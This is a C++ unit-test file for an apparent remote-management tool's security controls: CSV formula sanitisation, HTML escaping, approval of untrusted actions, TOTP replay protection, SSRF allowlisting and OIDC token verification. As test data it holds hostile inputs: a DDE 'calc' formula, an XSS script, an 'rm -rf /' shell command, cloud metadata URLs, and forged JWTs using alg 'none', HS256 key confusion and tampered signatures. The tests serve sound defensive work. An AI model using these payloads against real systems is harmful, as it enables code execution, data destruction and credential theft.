TEST(RmmV7Test, P1CsvFormulaSanitizationAndStaticHtmlReport) {
    using namespace mass::rmm;
    EXPECT_EQ(sanitize_csv_cell("=CMD|' /C calc'!A0"), "'=CMD|' /C calc'!A0");
    EXPECT_EQ(sanitize_csv_cell("+1+1"), "'+1+1");
    EXPECT_EQ(sanitize_csv_cell("-2+3"), "'-2+3");
    EXPECT_EQ(sanitize_csv_cell("@SUM(A1:A2)"), "'@SUM(A1:A2)");
    EXPECT_EQ(sanitize_csv_cell("  =HYPERLINK(\"http://x\")"), "\"'  =HYPERLINK(\"\"http://x\"\")\"");
    EXPECT_EQ(sanitize_csv_cell("normal-value"), "normal-value");

    EXPECT_EQ(escape_html("<script>alert('x')</script>"), "&lt;script&gt;alert(&#39;x&#39;)&lt;/script&gt;");
    const nlohmann::json rep = {
        {"health_score_pct", 92.5},
        {"availability_pct", 99.0},
        {"patch_compliance_pct", 85.0},
        {"open_alerts", 1},
        {"disk_hotspots", nlohmann::json::array({{{"node_id", "<b>bad</b>"}, {"mount", "C:\\"}, {"percent", 91.2}}})}
    };
    const std::string html = render_summary_report_html(rep);
    EXPECT_NE(html.find("Content-Security-Policy"), std::string::npos);
    EXPECT_EQ(html.find("<b>bad</b>"), std::string::npos);
    EXPECT_NE(html.find("&lt;b&gt;bad&lt;/b&gt;"), std::string::npos);
}

TEST(RmmV7Test, P1AlertTriageUntrustedOriginNeverAutoExecutes) {
    using namespace mass::rmm;
    const auto v_strict = enforce_policy(
        "srv-01", "service.control", {{"service", "nginx"}, {"op", "restart"}},
        "alert_triage", "alert_triage", "admin", "strict", "strict", "", true);
    EXPECT_EQ(v_strict.decision, PolicyDecision::PendingApproval);
    EXPECT_TRUE(v_strict.untrusted_origin);

    const auto v_hybrid = enforce_policy(
        "srv-01", "shell.exec", {{"command", "rm -rf /"}},
        "alert_triage", "alert_triage", "technician", "hybrid", "hybrid", "", true);
    EXPECT_EQ(v_hybrid.decision, PolicyDecision::PendingApproval);
    EXPECT_TRUE(v_hybrid.untrusted_origin);
}

TEST(RmmV7Test, P1TotpReplayProtectionHmacTemplatesAndSsrfAllowlist) {
    using namespace mass::rmm;
    const std::string secret = generate_totp_secret_base32(20);
    ASSERT_GE(secret.size(), 16u);
    const std::int64_t t = 1700000010;
    const auto code = generate_totp_sha1(secret, t);
    ASSERT_TRUE(code.has_value());

    std::int64_t step = 0;
    EXPECT_TRUE(verify_totp_sha1(secret, *code, t, 1, 0, &step));
    EXPECT_GT(step, 0);
    EXPECT_FALSE(verify_totp_sha1(secret, *code, t, 1, step, nullptr));
    const auto code_next = generate_totp_sha1(secret, t + 30);
    ASSERT_TRUE(code_next.has_value());
    EXPECT_TRUE(verify_totp_sha1(secret, *code_next, t + 30, 1, step, nullptr));

    const std::string sig = compute_webhook_hmac_sha256("mysecret", "1700000000", "{\"a\":1}");
    EXPECT_EQ(sig.rfind("sha256=", 0), 0u);
    EXPECT_EQ(sig.size(), 71u);
    EXPECT_EQ(sig, compute_webhook_hmac_sha256("mysecret", "1700000000", "{\"a\":1}"));
    EXPECT_NE(sig, compute_webhook_hmac_sha256("wrong", "1700000000", "{\"a\":1}"));

    const std::string rendered = render_notification_template(
        "[{{severity}}] {{title}}",
        {{"severity", "critical"}, {"title", "{{secret}}"}});
    EXPECT_EQ(rendered, "[critical] {{secret}}");

    const auto blocked_meta = validate_outbound_url_with_allowlist(
        "https://169.254.169.254/latest/meta-data/", false, false, {"169.254.0.0/16", "10.0.0.0/8"});
    EXPECT_FALSE(blocked_meta.allowed);
    const auto blocked_gmeta = validate_outbound_url_with_allowlist(
        "https://metadata.google.internal/computeMetadata/v1/", false, false, {"10.0.0.0/8"});
    EXPECT_FALSE(blocked_gmeta.allowed);
    const auto allowed_lan = validate_outbound_url_with_allowlist(
        "https://10.10.1.50:8443/hook", false, false, {"10.0.0.0/8"});
    EXPECT_TRUE(allowed_lan.allowed);
    const auto denied_lan = validate_outbound_url_with_allowlist(
        "https://192.168.1.50/hook", false, false, {"10.0.0.0/8"});
    EXPECT_FALSE(denied_lan.allowed);
}

namespace {

std::string oidc_bn_to_b64url(const BIGNUM* bn, std::size_t pad_to = 0) {
    const int n = BN_num_bytes(bn);
    const std::size_t sz = std::max<std::size_t>(pad_to, static_cast<std::size_t>(std::max(0, n)));
    std::vector<std::uint8_t> buf(sz, 0);
    if (n > 0) {
        BN_bn2bin(bn, buf.data() + (sz - static_cast<std::size_t>(n)));
    }
    return mass::crypto::base64url_encode(std::span<const std::uint8_t>(buf.data(), buf.size()));
}

std::string oidc_b64url_str(const std::string& s) {
    return mass::crypto::base64url_encode(std::span<const std::uint8_t>(
        reinterpret_cast<const std::uint8_t*>(s.data()), s.size()));
}

std::string mint_test_jwt(EVP_PKEY* pkey, const std::string& alg, const std::string& kid, const nlohmann::json& claims) {
    const nlohmann::json hdr = {{"alg", alg}, {"typ", "JWT"}, {"kid", kid}};
    const std::string input = oidc_b64url_str(hdr.dump()) + "." + oidc_b64url_str(claims.dump());
    EVP_MD_CTX* ctx = EVP_MD_CTX_new();
    std::size_t sig_len = 0;
    EXPECT_EQ(EVP_DigestSignInit(ctx, nullptr, EVP_sha256(), nullptr, pkey), 1);
    EXPECT_EQ(EVP_DigestSign(ctx, nullptr, &sig_len,
                             reinterpret_cast<const unsigned char*>(input.data()), input.size()), 1);
    std::vector<std::uint8_t> sig(sig_len);
    EXPECT_EQ(EVP_DigestSign(ctx, sig.data(), &sig_len,
                             reinterpret_cast<const unsigned char*>(input.data()), input.size()), 1);
    sig.resize(sig_len);
    EVP_MD_CTX_free(ctx);

    if (alg == "ES256") {
        const unsigned char* p = sig.data();
        ECDSA_SIG* es = d2i_ECDSA_SIG(nullptr, &p, static_cast<long>(sig.size()));
        EXPECT_NE(es, nullptr);
        const BIGNUM* r = nullptr;
        const BIGNUM* s = nullptr;
        ECDSA_SIG_get0(es, &r, &s);
        std::vector<std::uint8_t> p1363(64, 0);
        BN_bn2binpad(r, p1363.data(), 32);
        BN_bn2binpad(s, p1363.data() + 32, 32);
        ECDSA_SIG_free(es);
        return input + "." + mass::crypto::base64url_encode(std::span<const std::uint8_t>(p1363.data(), p1363.size()));
    }
    return input + "." + mass::crypto::base64url_encode(std::span<const std::uint8_t>(sig.data(), sig.size()));
}

} // namespace

TEST(OidcSecurityTest, PkceJwksRs256Es256AndNegativeCases) {
    const auto pkce = mass::oidc::generate_pkce_s256();
    EXPECT_GE(pkce.code_verifier.size(), 43u);
    const auto expect_dig = mass::crypto::sha256_bytes(std::span<const std::uint8_t>(
        reinterpret_cast<const std::uint8_t*>(pkce.code_verifier.data()), pkce.code_verifier.size()));
    EXPECT_EQ(pkce.code_challenge, mass::crypto::base64url_encode(std::span<const std::uint8_t>(expect_dig.data(), expect_dig.size())));

    const std::int64_t now = 1750000000;
    const std::string iss = "https://idp.example.com/realms/mast";
    const std::string aud = "mast-webui";
    const std::string nonce = "nonce-12345";
    const nlohmann::json valid_claims = {
        {"iss", iss}, {"aud", aud}, {"sub", "user-42"}, {"email", "ops@example.com"},
        {"exp", now + 300}, {"nbf", now - 10}, {"iat", now}, {"nonce", nonce},
        {"groups", nlohmann::json::array({"mast-admins"})}
    };

    EVP_PKEY* rsa_key = EVP_RSA_gen(2048);
    ASSERT_NE(rsa_key, nullptr);
    BIGNUM* rsa_n = nullptr;
    BIGNUM* rsa_e = nullptr;
    ASSERT_EQ(EVP_PKEY_get_bn_param(rsa_key, OSSL_PKEY_PARAM_RSA_N, &rsa_n), 1);
    ASSERT_EQ(EVP_PKEY_get_bn_param(rsa_key, OSSL_PKEY_PARAM_RSA_E, &rsa_e), 1);
    const nlohmann::json rsa_jwk = {
        {"kty", "RSA"}, {"use", "sig"}, {"kid", "rsa-1"},
        {"n", oidc_bn_to_b64url(rsa_n)}, {"e", oidc_bn_to_b64url(rsa_e)}
    };
    BN_free(rsa_n);
    BN_free(rsa_e);

    EVP_PKEY* ec_key = EVP_EC_gen("P-256");
    ASSERT_NE(ec_key, nullptr);
    BIGNUM* ec_x = nullptr;
    BIGNUM* ec_y = nullptr;
    ASSERT_EQ(EVP_PKEY_get_bn_param(ec_key, OSSL_PKEY_PARAM_EC_PUB_X, &ec_x), 1);
    ASSERT_EQ(EVP_PKEY_get_bn_param(ec_key, OSSL_PKEY_PARAM_EC_PUB_Y, &ec_y), 1);
    const nlohmann::json ec_jwk = {
        {"kty", "EC"}, {"use", "sig"}, {"crv", "P-256"}, {"kid", "ec-1"},
        {"x", oidc_bn_to_b64url(ec_x, 32)}, {"y", oidc_bn_to_b64url(ec_y, 32)}
    };
    BN_free(ec_x);
    BN_free(ec_y);

    const nlohmann::json jwks = {{"keys", nlohmann::json::array({rsa_jwk, ec_jwk})}};

    const std::string rs_jwt = mint_test_jwt(rsa_key, "RS256", "rsa-1", valid_claims);
    const auto rs_ok = mass::oidc::verify_oidc_id_token(rs_jwt, jwks, iss, aud, nonce, now);
    EXPECT_TRUE(rs_ok.ok) << rs_ok.error;
    EXPECT_EQ(rs_ok.alg, "RS256");

    const std::string es_jwt = mint_test_jwt(ec_key, "ES256", "ec-1", valid_claims);
    const auto es_ok = mass::oidc::verify_oidc_id_token(es_jwt, jwks, iss, aud, nonce, now);
    EXPECT_TRUE(es_ok.ok) << es_ok.error;
    EXPECT_EQ(es_ok.alg, "ES256");

    const std::string none_jwt = oidc_b64url_str(R"({"alg":"none"})") + "." + oidc_b64url_str(valid_claims.dump()) + ".sig";
    EXPECT_FALSE(mass::oidc::verify_oidc_id_token(none_jwt, jwks, iss, aud, nonce, now).ok);

    const std::string hs_jwt = oidc_b64url_str(R"({"alg":"HS256","kid":"rsa-1"})") + "." + oidc_b64url_str(valid_claims.dump()) + ".c2ln";
    EXPECT_FALSE(mass::oidc::verify_oidc_id_token(hs_jwt, jwks, iss, aud, nonce, now).ok);

    std::string tampered = rs_jwt;
    const auto sig_dot = tampered.rfind('.');
    ASSERT_NE(sig_dot, std::string::npos);
    const std::size_t flip_idx = sig_dot + 12;
    ASSERT_LT(flip_idx, tampered.size());
    tampered[flip_idx] = (tampered[flip_idx] == 'A') ? 'B' : 'A';
    EXPECT_FALSE(mass::oidc::verify_oidc_id_token(tampered, jwks, iss, aud, nonce, now).ok);

    auto exp_claims = valid_claims;
    exp_claims["exp"] = now - 300;
    EXPECT_FALSE(mass::oidc::verify_oidc_id_token(mint_test_jwt(rsa_key, "RS256", "rsa-1", exp_claims), jwks, iss, aud, nonce, now).ok);

    auto nbf_claims = valid_claims;
    nbf_claims["nbf"] = now + 300;
    EXPECT_FALSE(mass::oidc::verify_oidc_id_token(mint_test_jwt(rsa_key, "RS256", "rsa-1", nbf_claims), jwks, iss, aud, nonce, now).ok);

    EXPECT_FALSE(mass::oidc::verify_oidc_id_token(rs_jwt, jwks, "https://evil.example.com", aud, nonce, now).ok);
    EXPECT_FALSE(mass::oidc::verify_oidc_id_token(rs_jwt, jwks, iss, "other-client", nonce, now).ok);
    EXPECT_FALSE(mass::oidc::verify_oidc_id_token(rs_jwt, jwks, iss, aud, "wrong-nonce", now).ok);

    auto multi_aud = valid_claims;
    multi_aud["aud"] = nlohmann::json::array({aud, "other-aud"});
    EXPECT_FALSE(mass::oidc::verify_oidc_id_token(mint_test_jwt(rsa_key, "RS256", "rsa-1", multi_aud), jwks, iss, aud, nonce, now).ok);
    multi_aud["azp"] = aud;
    EXPECT_TRUE(mass::oidc::verify_oidc_id_token(mint_test_jwt(rsa_key, "RS256", "rsa-1", multi_aud), jwks, iss, aud, nonce, now).ok);

    EVP_PKEY* weak_rsa = EVP_RSA_gen(1024);
    ASSERT_NE(weak_rsa, nullptr);
    BIGNUM* wn = nullptr;
    BIGNUM* we = nullptr;
    ASSERT_EQ(EVP_PKEY_get_bn_param(weak_rsa, OSSL_PKEY_PARAM_RSA_N, &wn), 1);
    ASSERT_EQ(EVP_PKEY_get_bn_param(weak_rsa, OSSL_PKEY_PARAM_RSA_E, &we), 1);
    const nlohmann::json weak_jwks = {{"keys", nlohmann::json::array({
        {{"kty", "RSA"}, {"use", "sig"}, {"kid", "weak-1"}, {"n", oidc_bn_to_b64url(wn)}, {"e", oidc_bn_to_b64url(we)}}
    })}};
    BN_free(wn);
    BN_free(we);
    EXPECT_FALSE(mass::oidc::verify_oidc_id_token(mint_test_jwt(weak_rsa, "RS256", "weak-1", valid_claims), weak_jwks, iss, aud, nonce, now).ok);
    EVP_PKEY_free(weak_rsa);

    const nlohmann::json rmap = {{"mast-admins", "admin"}, {"default", "admin"}};
    const auto m_ok = mass::oidc::map_oidc_claims_to_rbac(valid_claims, "groups", rmap);
    EXPECT_TRUE(m_ok.ok);
    EXPECT_EQ(m_ok.role, "admin");
    auto no_grp = valid_claims;
    no_grp["groups"] = nlohmann::json::array({"random-group"});
    EXPECT_FALSE(mass::oidc::map_oidc_claims_to_rbac(no_grp, "groups", rmap).ok);
    EXPECT_FALSE(mass::oidc::map_oidc_claims_to_rbac(valid_claims, "groups", nlohmann::json::object()).ok);

    mass::oidc::OidcDiscoveryCache cache;
    const auto ssrf = cache.fetch_discovery("http://169.254.169.254/latest/meta-data", false);
    EXPECT_FALSE(ssrf.ok);

    EVP_PKEY_free(rsa_key);
    EVP_PKEY_free(ec_key);
}
